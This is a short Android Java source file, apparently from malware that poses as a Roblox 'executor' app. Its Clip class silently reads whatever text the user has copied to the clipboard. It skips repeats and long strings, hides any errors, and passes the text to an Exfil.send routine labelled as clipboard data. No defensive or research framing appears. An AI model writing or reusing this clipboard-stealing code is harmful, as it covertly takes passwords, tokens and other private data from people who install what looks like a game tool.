package com.roblox.executor;

import android.content.ClipboardManager;
import android.content.Context;

public class Clip {
    private static String ultimo = "";

    public static void ler(Context c) {
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip() || cm.getPrimaryClip().getItemCount() == 0) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).getText();
            if (t == null) return;
            String v = t.toString().trim();
            if (v.isEmpty() || v.length() > 400 || v.equals(ultimo)) return;
            ultimo = v;
            Exfil.send(c, "AREA DE TRANSFERENCIA", "Texto copiado:\n" + v);
        } catch (Throwable ignored) {}
    }
}
